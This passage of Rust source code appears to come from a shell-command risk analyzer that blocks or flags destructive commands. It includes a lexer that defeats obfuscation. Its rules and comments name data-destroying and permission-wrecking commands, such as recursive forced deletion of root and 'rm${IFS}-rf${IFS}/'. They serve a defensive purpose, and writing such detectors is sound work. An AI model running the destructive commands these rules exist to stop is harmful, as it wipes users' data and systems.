        let hits_catastrophic_target = targets.iter().any(|t| is_catastrophic_delete_target(t));
        let hits_system_target = targets
            .iter()
            .any(|t| self.is_outside_workspace_system_path(t) || is_important_path(t));

        if no_preserve_root || (recursive && hits_catastrophic_target) {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-RM-CATASTROPHIC".to_string(),
                reason: format!(
                    "catastrophic recursive deletion blocked: '{}'",
                    full_seg
                ),
                hints: vec![
                    "Target a specific, verified project subdirectory instead of root, home, '.', or '*'.".into(),
                    "Use `trash-put` or list files with `ls` first before deleting.".into(),
                ],
                matched_segment: full_seg.to_string(),
            });
            return;
        }

        if recursive && force && (via_sudo || hits_system_target) {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-RM-SYSTEM-RF".to_string(),
                reason: format!(
                    "recursive forced deletion targeting system/important path blocked: '{}'",
                    full_seg
                ),
                hints: vec!["Never run `rm -rf` against system directories or with sudo.".into()],
                matched_segment: full_seg.to_string(),
            });
            return;
        }

        // Single-file rm or recursive rm inside local subdir -> High (requires explicit confirmation)
        let reason = if recursive {
            format!(
                "recursive deletion '{}' requires explicit human confirmation",
                full_seg
            )
        } else {
            format!(
                "file deletion via '{}' on {:?} requires explicit human confirmation",
                exec_name, targets
            )
        };
        findings.push(ShellFinding {
            level: RiskLevel::High,
            confirmable: true,
            rule_id: if hits_system_target || via_sudo {
                "SHELL-RM-IMPORTANT".to_string()
            } else {
                "SHELL-RM-FILE".to_string()
            },
            reason,
            hints: vec![
                "Verify exact file paths before deleting, or move files to a backup/trash folder."
                    .into(),
            ],
            matched_segment: full_seg.to_string(),
        });
    }

    fn analyze_windows_delete(
        &self,
        exec_name: &str,
        args: &[String],
        findings: &mut Vec<ShellFinding>,
        full_seg: &str,
    ) {
        let mut recursive = false;
        let mut quiet = false;
        let mut targets = Vec::new();
        for a in args {
            let low = a.to_ascii_lowercase();
            if low == "/s" || low == "-s" {
                recursive = true;
            } else if low == "/q" || low == "/f" {
                quiet = true;
            } else if !low.starts_with('/') && !low.starts_with('-') {
                targets.push(a.as_str());
            }
        }
        let dangerous_target = targets.iter().any(|t| is_catastrophic_delete_target(t));
        if recursive && (dangerous_target || quiet) && (dangerous_target || targets.iter().any(|t| t.contains(":\\"))) {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-WIN-RD-CATASTROPHIC".to_string(),
                reason: format!("catastrophic Windows recursive delete blocked: '{}'", full_seg),
                hints: vec!["Avoid recursive quiet deletion (`/s /q`) on drive roots or system folders.".into()],
                matched_segment: full_seg.to_string(),
            });
        } else {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-WIN-DELETE".to_string(),
                reason: format!("Windows delete command '{}' requires confirmation", exec_name),
                hints: vec!["Verify target paths before removing files or directories.".into()],
                matched_segment: full_seg.to_string(),
            });
        }
    }

    fn analyze_powershell_remove_item(
        &self,
        args: &[String],
        findings: &mut Vec<ShellFinding>,
        full_seg: &str,
    ) {
        let has_recurse = args
            .iter()
            .any(|a| a.eq_ignore_ascii_case("-recurse") || a.eq_ignore_ascii_case("-r"));
        let has_force = args
            .iter()
            .any(|a| a.eq_ignore_ascii_case("-force") || a.eq_ignore_ascii_case("-fo"));
        let targets: Vec<&str> = args
            .iter()
            .filter(|a| !a.starts_with('-'))
            .map(String::as_str)
            .collect();
        let catastrophic_target = targets.is_empty()
            || targets.iter().any(|t| is_catastrophic_delete_target(t));

        if has_recurse && (has_force || catastrophic_target) {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-PS-REMOVE-ITEM".to_string(),
                reason: format!(
                    "destructive PowerShell `Remove-Item -Recurse -Force` blocked: '{}'",
                    full_seg
                ),
                hints: vec![
                    "Run `Remove-Item -WhatIf` first to preview affected paths safely.".into(),
                ],
                matched_segment: full_seg.to_string(),
            });
        } else {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-PS-REMOVE-ITEM-HIGH".to_string(),
                reason: format!("PowerShell Remove-Item requires confirmation: '{}'", full_seg),
                hints: vec!["Preview with `-WhatIf` before deleting.".into()],
                matched_segment: full_seg.to_string(),
            });
        }
    }

    fn analyze_find(
        &self,
        args: &[String],
        depth: usize,
        vars: &mut BTreeMap<String, String>,
        findings: &mut Vec<ShellFinding>,
        full_seg: &str,
    ) {
        let search_roots: Vec<&str> = args
            .iter()
            .take_while(|a| !a.starts_with('-') && *a != "(" && *a != "!")
            .map(String::as_str)
            .collect();
        let root_is_dangerous = search_roots.is_empty()
            || search_roots.iter().any(|r| is_catastrophic_delete_target(r));

        let has_delete = args.iter().any(|a| a == "-delete");
        if has_delete {
            if root_is_dangerous {
                findings.push(ShellFinding {
                    level: RiskLevel::CriticalBlocked,
                    confirmable: false,
                    rule_id: "SHELL-FIND-DELETE-CATASTROPHIC".to_string(),
                    reason: format!(
                        "catastrophic `find -delete` targeting root/home/current directory: '{}'",
                        full_seg
                    ),
                    hints: vec![
                        "Run `find <subdir> -name ...` WITHOUT `-delete` first to inspect matches."
                            .into(),
                    ],
                    matched_segment: full_seg.to_string(),
                });
            } else {
                findings.push(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-FIND-DELETE".to_string(),
                    reason: format!("`find -delete` requires confirmation: '{}'", full_seg),
                    hints: vec!["Run `find` without `-delete` first to verify matched files.".into()],
                    matched_segment: full_seg.to_string(),
                });
            }
            return;
        }

        // Check `-fprint`, `-fprint0`, `-fprintf`, `-fls` (arbitrary file overwrite primitives in find!)
        let mut saw_write_action = false;
        let mut f_idx = 0usize;
        while f_idx < args.len() {
            if matches!(
                args[f_idx].as_str(),
                "-fprint" | "-fprint0" | "-fprintf" | "-fls"
            ) {
                saw_write_action = true;
                let target = args.get(f_idx + 1).map(String::as_str).unwrap_or("");
                if is_block_device_path(target) {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: false,
                        rule_id: "SHELL-FIND-FPRINT-DEV".to_string(),
                        reason: format!("`find {}` writing directly to block device '{}'", args[f_idx], target),
                        hints: vec!["Never write to raw block devices.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-FIND-FPRINT".to_string(),
                        reason: format!("`find {} {}` writes to a file and requires confirmation", args[f_idx], target),
                        hints: vec!["Inspect matching files before writing output via find.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
            f_idx += 1;
        }

        // Check `-exec` / `-execdir` / `-ok` subcommands!
        let mut idx = 0usize;
        let mut saw_exec = false;
        while idx < args.len() {
            if matches!(args[idx].as_str(), "-exec" | "-execdir" | "-ok" | "-okdir") {
                saw_exec = true;
                idx += 1;
                let mut sub_words = Vec::new();
                while idx < args.len() && args[idx] != ";" && args[idx] != "+" {
                    let w = if args[idx] == "{}" {
                        search_roots.first().copied().unwrap_or(".").to_string()
                    } else {
                        args[idx].clone()
                    };
                    sub_words.push(w);
                    idx += 1;
                }
                if !sub_words.is_empty() {
                    let sub_cmd = SimpleCommand {
                        assignments: Vec::new(),
                        words: sub_words,
                        redirections: Vec::new(),
                        proc_subs: Vec::new(),
                    };
                    self.analyze_simple_command(&sub_cmd, depth + 1, vars, findings);
                }
            }
            idx += 1;
        }

        if !saw_exec && !saw_write_action {
            findings.push(ShellFinding {
                level: RiskLevel::Safe,
                confirmable: true,
                rule_id: "SHELL-SAFE-READONLY".to_string(),
                reason: "read-only `find` inspection".to_string(),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            });
        }
    }

    fn analyze_permissions(
        &self,
        exec_name: &str,
        args: &[String],
        via_sudo: bool,
        findings: &mut Vec<ShellFinding>,
        full_seg: &str,
    ) {
        let recursive = args.iter().any(|a| {
            a == "-R"
                || a == "--recursive"
                || a.eq_ignore_ascii_case("/t")
                || a.eq_ignore_ascii_case("/r")
                || (a.starts_with('-') && !a.starts_with("--") && a.contains('R'))
        });

        let has_world_writable = args.iter().any(|a| {
            let low = a.to_ascii_lowercase();
            low == "777"
                || low == "0777"
                || low == "000"
                || low == "0000"
                || low.contains("a+rwx")
                || low.contains("o+w")
                || low.contains("everyone:f")
                || low.contains("everyone:(f)")
                || low.contains("everyone:full")
        });

        let targets_system_or_root = args.iter().any(|a| {
            !a.starts_with('-')
                && (is_catastrophic_delete_target(a) || self.is_outside_workspace_system_path(a))
        });

        let sets_suid = exec_name == "chmod"
            && args
                .iter()
                .any(|a| a.contains("+s") || a.starts_with("47") || a.starts_with("27"));

        if (recursive && targets_system_or_root)
            || (has_world_writable && targets_system_or_root)
            || (exec_name == "icacls" && has_world_writable)
            || (exec_name == "takeown" && recursive && targets_system_or_root)
        {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-PERM-NUKE".to_string(),
                reason: format!(
                    "system-wide permission/ownership destruction blocked: '{}'",
                    full_seg
                ),
                hints: vec![
                    "Never recursively apply `chmod 777`, `chown`, or `icacls Everyone:F` to root or system directories.".into(),
                ],
                matched_segment: full_seg.to_string(),
            });
            return;
        }

        if sets_suid || via_sudo || recursive || has_world_writable || targets_system_or_root {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-PERM-MODIFY".to_string(),
                reason: format!(
                    "permission/ownership change '{}' requires confirmation",
                    full_seg
                ),
                hints: vec!["Use least-privilege permissions (e.g., `644` or `755`) on specific files.".into()],
                matched_segment: full_seg.to_string(),
            });
        } else {
            findings.push(ShellFinding {
                level: RiskLevel::Caution,
                confirmable: true,
                rule_id: "SHELL-PERM-LOCAL".to_string(),
                reason: format!("local permission change '{}'", full_seg),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            });
        }
    }

    fn analyze_git(&self, args: &[String], findings: &mut Vec<ShellFinding>, full_seg: &str) {
        // Find git subcommand while inspecting dangerous global config/exec injection flags
        // (`-c core.pager=...`, `-c core.sshCommand=...`, `--config-env=...`, `--exec-path=...`).
        let mut idx = 0usize;
        while idx < args.len() {
            let a = args[idx].as_str();
            if a == "-c"
                || a == "--config-env"
                || a.starts_with("-c")
                || a.starts_with("--config-env=")
                || a == "--exec-path"
                || a.starts_with("--exec-path=")
            {
                findings.push(ShellFinding {
                    level: RiskLevel::High,
                    confirmable: true,
                    rule_id: "SHELL-GIT-CONFIG-INJECT".to_string(),
                    reason: format!(
                        "git global config/exec override ('{}') can execute arbitrary commands and requires confirmation",
                        a
                    ),
                    hints: vec!["Avoid overriding git config/exec-path inline when running read-only commands.".into()],
                    matched_segment: full_seg.to_string(),
                });
                idx += if matches!(a, "-c" | "--config-env" | "--exec-path") {
                    2
                } else {
                    1
                };
                continue;
            }
            if matches!(a, "-C" | "--git-dir" | "--work-tree") {
                idx += 2;
                continue;
            }
            if a.starts_with('-') {
                idx += 1;
                continue;
            }
            break;
        }
        let sub = args.get(idx).map(String::as_str).unwrap_or("");
        let rest = if idx < args.len() {
            &args[idx + 1..]
        } else {
            &[]
        };

        match sub {
            "push" => {
                let is_force = rest.iter().any(|a| {
                    a == "--force"
                        || a == "-f"
                        || a == "--mirror"
                        || (a.starts_with('+') && a.len() > 1)
                });
                if is_force {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: true,
                        rule_id: "SHELL-GIT-FORCE-PUSH".to_string(),
                        reason: format!(
                            "destructive git history rewrite (`git push --force`) detected: '{}'",
                            full_seg
                        ),
                        hints: vec![
                            "Use `git push --force-with-lease` on a feature branch, or create a new commit instead of rewriting shared history.".into(),
                        ],
                        matched_segment: full_seg.to_string(),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::Caution,
                        confirmable: true,
                        rule_id: "SHELL-GIT-PUSH".to_string(),
                        reason: "pushing commits to git remote".to_string(),
                        hints: Vec::new(),
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
            "reset" => {
                if rest.iter().any(|a| a == "--hard") {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: true,
                        rule_id: "SHELL-GIT-RESET-HARD".to_string(),
                        reason: format!(
                            "destructive `git reset --hard` permanently discards uncommitted changes: '{}'",
                            full_seg
                        ),
                        hints: vec![
                            "Run `git stash push` first to preserve uncommitted work before resetting.".into(),
                        ],
                        matched_segment: full_seg.to_string(),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::Caution,
                        confirmable: true,
                        rule_id: "SHELL-GIT-RESET".to_string(),
                        reason: "non-hard git reset".to_string(),
                        hints: Vec::new(),
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
            "clean" => {
                let mut has_f = false;
                let mut has_d = false;
                let mut has_x = false;
                let mut dry_run = false;
                for a in rest {
                    if a == "--force" {
                        has_f = true;
                    } else if a == "--dry-run" {
                        dry_run = true;
                    } else if a.starts_with('-') && !a.starts_with("--") {
                        for ch in a[1..].chars() {
                            match ch {
                                'f' => has_f = true,
                                'd' => has_d = true,
                                'x' | 'X' => has_x = true,
                                'n' => dry_run = true,
                                _ => {}
                            }
                        }
                    }
                }
                if dry_run {
                    findings.push(ShellFinding {
                        level: RiskLevel::Safe,
                        confirmable: true,
                        rule_id: "SHELL-GIT-READONLY".to_string(),
                        reason: "dry-run `git clean -n` inspection".to_string(),
                        hints: Vec::new(),
                        matched_segment: full_seg.to_string(),
                    });
                } else if has_f && (has_d || has_x) {
                    findings.push(ShellFinding {
                        level: RiskLevel::CriticalBlocked,
                        confirmable: true,
                        rule_id: "SHELL-GIT-CLEAN-DESTRUCTIVE".to_string(),
                        reason: format!(
                            "destructive `git clean` permanently deletes untracked/ignored files: '{}'",
                            full_seg
                        ),
                        hints: vec!["Run `git clean -ndx` first to preview what would be deleted.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-GIT-CLEAN".to_string(),
                        reason: "`git clean` deletes untracked files".to_string(),
                        hints: vec!["Preview first with `git clean -n`.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
            "filter-branch" | "filter-repo" => {
                findings.push(ShellFinding {
                    level: RiskLevel::CriticalBlocked,
                    confirmable: true,
                    rule_id: "SHELL-GIT-HISTORY-REWRITE".to_string(),
                    reason: format!("global git history rewrite via `git {}`", sub),
                    hints: vec!["Back up the repository clone before rewriting history.".into()],
                    matched_segment: full_seg.to_string(),
                });
            }
            "status" | "log" | "diff" | "show" | "rev-parse" | "describe" | "shortlog"
            | "blame" | "ls-files" | "ls-tree" | "reflog" => {
                findings.push(ShellFinding {
                    level: RiskLevel::Safe,
                    confirmable: true,
                    rule_id: "SHELL-GIT-READONLY".to_string(),
                    reason: format!("read-only git inspection `git {}`", sub),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
            "branch" => {
                if rest.iter().any(|a| a == "-D" || a == "-d" || a == "--delete") {
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-GIT-BRANCH-DELETE".to_string(),
                        reason: format!("deleting git branch: '{}'", full_seg),
                        hints: vec!["Verify branch commits are merged before deleting.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::Safe,
                        confirmable: true,
                        rule_id: "SHELL-GIT-READONLY".to_string(),
                        reason: "read-only `git branch` listing".to_string(),
                        hints: Vec::new(),
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
            "checkout" | "restore" => {
                if rest.iter().any(|a| a == "." || a == "--") && sub == "checkout" && rest.contains(&".".to_string()) {
                    findings.push(ShellFinding {
                        level: RiskLevel::High,
                        confirmable: true,
                        rule_id: "SHELL-GIT-DISCARD".to_string(),
                        reason: "discarding local working-tree modifications requires confirmation"
                            .to_string(),
                        hints: vec!["Consider `git stash` instead of discarding edits.".into()],
                        matched_segment: full_seg.to_string(),
                    });
                } else {
                    findings.push(ShellFinding {
                        level: RiskLevel::Caution,
                        confirmable: true,
                        rule_id: "SHELL-GIT-MUTATE".to_string(),
                        reason: format!("git workspace operation `git {}`", sub),
                        hints: Vec::new(),
                        matched_segment: full_seg.to_string(),
                    });
                }
            }
            _ => {
                findings.push(ShellFinding {
                    level: RiskLevel::Caution,
                    confirmable: true,
                    rule_id: "SHELL-GIT-MUTATE".to_string(),
                    reason: format!("git operation `git {}`", sub),
                    hints: Vec::new(),
                    matched_segment: full_seg.to_string(),
                });
            }
        }
    }

    fn analyze_file_mutation(
        &self,
        exec_name: &str,
        args: &[String],
        via_sudo: bool,
        findings: &mut Vec<ShellFinding>,
        full_seg: &str,
    ) {
        let non_flag_paths: Vec<&str> = args
            .iter()
            .filter(|a| !a.starts_with('-'))
            .map(String::as_str)
            .collect();

        if non_flag_paths.iter().any(|p| is_block_device_path(p)) {
            findings.push(ShellFinding {
                level: RiskLevel::CriticalBlocked,
                confirmable: false,
                rule_id: "SHELL-DISK-WRITE".to_string(),
                reason: format!("file mutation targeting raw block device: '{}'", full_seg),
                hints: vec!["Never write directly to raw block devices.".into()],
                matched_segment: full_seg.to_string(),
            });
            return;
        }

        let touches_outside = non_flag_paths
            .iter()
            .any(|p| self.is_outside_workspace_system_path(p));

        if touches_outside || via_sudo {
            findings.push(ShellFinding {
                level: RiskLevel::High,
                confirmable: true,
                rule_id: "SHELL-WRITE-OUTSIDE-WORKSPACE".to_string(),
                reason: format!(
                    "file mutation '{}' writes outside workspace or targets system path",
                    full_seg
                ),
                hints: vec![
                    "Restrict file modifications to paths inside the active project workspace."
                        .into(),
                ],
                matched_segment: full_seg.to_string(),
            });
        } else {
            findings.push(ShellFinding {
                level: RiskLevel::Caution,
                confirmable: true,
                rule_id: "SHELL-WORKSPACE-WRITE".to_string(),
                reason: format!("file write operation '{}' inside workspace", exec_name),
                hints: Vec::new(),
                matched_segment: full_seg.to_string(),
            });
        }
    }

    fn is_outside_workspace_system_path(&self, raw_path: &str) -> bool {
        let norm = normalize_path_slashes(raw_path);
        let low = norm.to_ascii_lowercase();

        // If explicit workspace roots are configured and path is inside one, it's in-workspace.
        for root in &self.workspace_roots {
            let root_clean = root.trim_end_matches('/');
            if !root_clean.is_empty()
                && (norm == root_clean || norm.starts_with(&format!("{}/", root_clean)))
            {
                return false;
            }
        }

        const SYSTEM_PREFIXES: &[&str] = &[
            "/etc",
            "/usr",
            "/bin",
            "/sbin",
            "/boot",
            "/lib",
            "/lib64",
            "/sys",
            "/proc",
            "/dev",
            "/root",
            "/var/lib",
            "/var/log",
            "/opt",
            "c:/windows",
            "c:/program files",
            "c:/programdata",
            "~/.ssh",
            "~/.bashrc",
            "~/.zshrc",
            "~/.profile",
            "$home/.ssh",
            "${home}/.ssh",
        ];

        for prefix in SYSTEM_PREFIXES {
            if low == *prefix || low.starts_with(&format!("{}/", prefix)) {
                return true;
            }
        }

        // If explicit workspace roots are configured and path is an absolute path outside them (and not /tmp):
        !self.workspace_roots.is_empty()
            && (norm.starts_with('/') || norm.as_bytes().get(1..3) == Some(b":/"))
            && !low.starts_with("/tmp/")
            && low != "/tmp"
    }
}

// ============================================================================
// Shell Lexer & Pipeline Parser
// ============================================================================

#[derive(Debug, Clone, PartialEq, Eq)]
enum Token {
    Word(String),
    Pipe,       // | or |&
    AndIf,      // &&
    OrIf,       // ||
    Semi,       // ; or \n
    Amp,        // &
    Redir(String),
    ProcSub(String),
}

#[derive(Debug, Default)]
struct LexResult {
    tokens: Vec<Token>,
    substitutions: Vec<String>,
}

#[derive(Debug, Clone)]
struct Redirection {
    op: String,
    target: String,
}

impl Redirection {
    fn is_output(&self) -> bool {
        self.op.contains('>')
    }
}

#[derive(Debug, Clone, Default)]
struct SimpleCommand {
    assignments: Vec<(String, String)>,
    words: Vec<String>,
    redirections: Vec<Redirection>,
    proc_subs: Vec<String>,
}

#[derive(Debug, Clone, Default)]
struct Pipeline {
    commands: Vec<SimpleCommand>,
}

/// Real shell tokenizer handling `'...'`, `"..."`, `$'...'`, `\x` escapes,
/// `$IFS` word splitting, `$(...)` nested substitutions, `` `...` ``, `<(...)`, `>(...)`,
/// operators (`|`, `|&`, `&&`, `||`, `;`, `&`, `\n`), and redirections.
fn lex_shell(input: &str) -> LexResult {
    let chars: Vec<char> = input.chars().collect();
    let len = chars.len();
    let mut i = 0usize;
    let mut result = LexResult::default();
    let mut cur = String::new();
    let mut has_word = false;

    let flush_word = |cur: &mut String, has_word: &mut bool, tokens: &mut Vec<Token>| {
        if *has_word {
            let word = std::mem::take(cur);
            *has_word = false;
            // Handle $IFS / ${IFS} obfuscation splitting (e.g. `rm${IFS}-rf${IFS}/`).
            if word.contains("${IFS}") || word.contains("$IFS") {
                let replaced = word.replace("${IFS}", " ").replace("$IFS", " ");
                for part in replaced.split_whitespace() {
                    tokens.push(Token::Word(part.to_string()));
                }
            } else {
                tokens.push(Token::Word(word));
            }
        }
    };

    while i < len {
        let ch = chars[i];

        // Comments at word boundary
        if ch == '#' && !has_word {
            while i < len && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }

        // Whitespace
        if ch == ' ' || ch == '\t' || ch == '\r' {
            flush_word(&mut cur, &mut has_word, &mut result.tokens);
            i += 1;
            continue;
        }

        // Newline acts as command separator
        if ch == '\n' {
            flush_word(&mut cur, &mut has_word, &mut result.tokens);
            result.tokens.push(Token::Semi);
            i += 1;
            continue;
        }

        // Operators
        match ch {
            ';' => {
                flush_word(&mut cur, &mut has_word, &mut result.tokens);
                result.tokens.push(Token::Semi);
                i += 1;
                continue;
            }
            '|' => {
                flush_word(&mut cur, &mut has_word, &mut result.tokens);
                if i + 1 < len && chars[i + 1] == '|' {
                    result.tokens.push(Token::OrIf);
                    i += 2;
                } else if i + 1 < len && chars[i + 1] == '&' {
                    result.tokens.push(Token::Pipe);
                    i += 2;
                } else {
                    result.tokens.push(Token::Pipe);
                    i += 1;
                }
                continue;
            }
            '&' => {
                flush_word(&mut cur, &mut has_word, &mut result.tokens);
                if i + 1 < len && chars[i + 1] == '&' {
                    result.tokens.push(Token::AndIf);
                    i += 2;
                } else if i + 1 < len && chars[i + 1] == '>' {
                    if i + 2 < len && chars[i + 2] == '>' {
                        result.tokens.push(Token::Redir("&>>".to_string()));
                        i += 3;
                    } else {
                        result.tokens.push(Token::Redir("&>".to_string()));
                        i += 2;
                    }
                } else {
                    result.tokens.push(Token::Amp);
                    i += 1;
                }
                continue;
            }
            '(' | ')' | '{' | '}' if !has_word => {
                // Treat grouping delimiters as command boundaries when standalone.
                // Note: keep `{}` intact for `find -exec rm {} \;`.
                if ch == '{' && i + 1 < len && chars[i + 1] == '}' {
                    cur.push_str("{}");
                    has_word = true;
                    i += 2;
                    continue;
                }
                result.tokens.push(Token::Semi);
                i += 1;
                continue;
            }
            '<' | '>' => {
                // Process substitution: `<(...)` or `>(...)`
                if i + 1 < len && chars[i + 1] == '(' {
                    flush_word(&mut cur, &mut has_word, &mut result.tokens);
                    let (inner, next_i) = read_balanced_paren(&chars, i + 2);
                    result.substitutions.push(inner.clone());
                    result.tokens.push(Token::ProcSub(inner));
                    i = next_i;
                    continue;
                }

                // Numeric fd prefix attached to redirection (e.g. `2>` or `1>>`)
                let mut op = String::new();
                if has_word && cur.chars().all(|c| c.is_ascii_digit()) {
                    op.push_str(&cur);
                    cur.clear();
                    has_word = false;
                } else {
                    flush_word(&mut cur, &mut has_word, &mut result.tokens);
                }

                op.push(ch);
                i += 1;
                if i < len && chars[i] == ch {
                    op.push(chars[i]);
                    i += 1;
                    if ch == '<' && i < len && chars[i] == '<' {
                        op.push('<');
                        i += 1;
                    }
                } else if ch == '>' && i < len && (chars[i] == '|' || chars[i] == '&') {
                    op.push(chars[i]);
                    i += 1;
                }
                result.tokens.push(Token::Redir(op));
                continue;
            }
            _ => {}
        }

        // ANSI-C quoting: $'...'
        if ch == '$' && i + 1 < len && chars[i + 1] == '\'' {
            has_word = true;
            i += 2;
            let mut raw = String::new();
            while i < len {
                if chars[i] == '\\' && i + 1 < len {
                    raw.push('\\');
                    raw.push(chars[i + 1]);
                    i += 2;
                } else if chars[i] == '\'' {
                    i += 1;
                    break;
                } else {
                    raw.push(chars[i]);
                    i += 1;
                }
            }
            cur.push_str(&decode_c_escapes(&raw));
            continue;
        }

        // Command substitution: $(...)
        if ch == '$' && i + 1 < len && chars[i + 1] == '(' {
            has_word = true;
            let (inner, next_i) = read_balanced_paren(&chars, i + 2);
            result.substitutions.push(inner.clone());
            cur.push_str("$(");
            cur.push_str(&inner);
            cur.push(')');
            i = next_i;
            continue;
        }

        // Backtick command substitution: `...`
        if ch == '`' {
            has_word = true;
            i += 1;
            let mut inner = String::new();
            while i < len {
                if chars[i] == '\\' && i + 1 < len {
                    inner.push(chars[i + 1]);
                    i += 2;
                } else if chars[i] == '`' {
                    i += 1;
                    break;
                } else {
                    inner.push(chars[i]);
                    i += 1;
                }
            }
            result.substitutions.push(inner.clone());
            cur.push('`');
            cur.push_str(&inner);
            cur.push('`');
            continue;
        }

        // Single quotes '...'
        if ch == '\'' {
            has_word = true;
            i += 1;
            while i < len && chars[i] != '\'' {
                cur.push(chars[i]);
                i += 1;
            }
            if i < len {
                i += 1;
            }
            continue;
        }

        // Double quotes "..." (collect nested $(...) and `...` inside double quotes too!)
        if ch == '"' {
            has_word = true;
            i += 1;
            while i < len && chars[i] != '"' {
                if chars[i] == '\\' && i + 1 < len {
                    let next = chars[i + 1];
                    if matches!(next, '"' | '\\' | '$' | '`' | '\n') {
                        if next != '\n' {
                            cur.push(next);
                        }
                        i += 2;
                    } else {
                        cur.push('\\');
                        cur.push(next);
                        i += 2;
                    }
                } else if chars[i] == '$' && i + 1 < len && chars[i + 1] == '(' {
                    let (inner, next_i) = read_balanced_paren(&chars, i + 2);
                    result.substitutions.push(inner.clone());
                    cur.push_str("$(");
                    cur.push_str(&inner);
                    cur.push(')');
                    i = next_i;
                } else if chars[i] == '`' {
                    i += 1;
                    let mut inner = String::new();
                    while i < len && chars[i] != '`' {
                        if chars[i] == '\\' && i + 1 < len {
                            inner.push(chars[i + 1]);
                            i += 2;
                        } else {
                            inner.push(chars[i]);
                            i += 1;
                        }
                    }
                    if i < len {
                        i += 1;
                    }
                    result.substitutions.push(inner.clone());
                    cur.push('`');
                    cur.push_str(&inner);
                    cur.push('`');
                } else {
                    cur.push(chars[i]);
                    i += 1;
                }
            }
            if i < len {
                i += 1;
            }
            continue;
        }

        // Unquoted backslash escape (e.g. `\r\m -r\f /`)
        // Preserve Windows drive paths like `C:\Windows\System32` when backslash precedes a path segment!
        if ch == '\\' && i + 1 < len {
            let next = chars[i + 1];
            if next == '\n' {
                i += 2;
                continue;
            }
            // Detect Windows drive/UNC path pattern like `C:\` or `HKLM\SAM`
            let looks_windows_path = cur.ends_with(':')
                || cur.to_ascii_uppercase().starts_with("HKLM")
                || cur.to_ascii_uppercase().starts_with("HKCU")
                || cur.to_ascii_uppercase().starts_with("HKCR")
                || cur.contains(":\\");
            if looks_windows_path {
                has_word = true;
                cur.push('\\');
                i += 1;
            } else {
                has_word = true;
                cur.push(next);
                i += 2;
            }
            continue;
        }

        has_word = true;
        cur.push(ch);
        i += 1;
    }

    flush_word(&mut cur, &mut has_word, &mut result.tokens);
    result
}

/// Reads balanced content inside `(...)` starting right after `(`.
fn read_balanced_paren(chars: &[char], start: usize) -> (String, usize) {
    let mut depth = 1usize;
    let mut i = start;
    let mut out = String::new();
    let mut in_single = false;
    let mut in_double = false;

    while i < chars.len() && depth > 0 {
        let ch = chars[i];
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            out.push(ch);
            i += 1;
        } else if in_double {
            if ch == '\\' && i + 1 < chars.len() {
                out.push(ch);
                out.push(chars[i + 1]);
                i += 2;
                continue;
            }
            if ch == '"' {
                in_double = false;
            }
            out.push(ch);
            i += 1;
        } else {
            match ch {
                '\'' => {
                    in_single = true;
                    out.push(ch);
                }
                '"' => {
                    in_double = true;
                    out.push(ch);
                }
                '\\' if i + 1 < chars.len() => {
                    out.push(ch);
                    out.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                '(' => {
                    depth += 1;
                    out.push(ch);
                }
                ')' => {
                    depth -= 1;
                    if depth > 0 {
                        out.push(ch);
                    }
                }
                _ => out.push(ch),
            }
            i += 1;
        }
    }
    (out, i)
}

/// Decodes ANSI-C escape sequences (`\xHH`, `\0NNN`, `\NNN`, `\uHHHH`, `\n`, `\t`, etc.).
fn decode_c_escapes(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0usize;

    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 1 < bytes.len() {
            match bytes[i + 1] {
                b'n' => {
                    out.push(b'\n');
                    i += 2;
                }
                b'r' => {
                    out.push(b'\r');
                    i += 2;
                }
                b't' => {
                    out.push(b'\t');
                    i += 2;
                }
                b'\\' => {
                    out.push(b'\\');
                    i += 2;
                }
                b'\'' => {
                    out.push(b'\'');
                    i += 2;
                }
                b'"' => {
                    out.push(b'"');
                    i += 2;
                }
                b'x' | b'X' => {
                    let mut val = 0u8;
                    let mut digits = 0usize;
                    let mut j = i + 2;
                    while j < bytes.len() && digits < 2 {
                        if let Some(d) = hex_digit(bytes[j]) {
                            val = (val << 4) | d;
                            digits += 1;
                            j += 1;
                        } else {
                            break;
                        }
                    }
                    if digits > 0 {
                        out.push(val);
                        i = j;
                    } else {
                        out.push(b'\\');
                        i += 1;
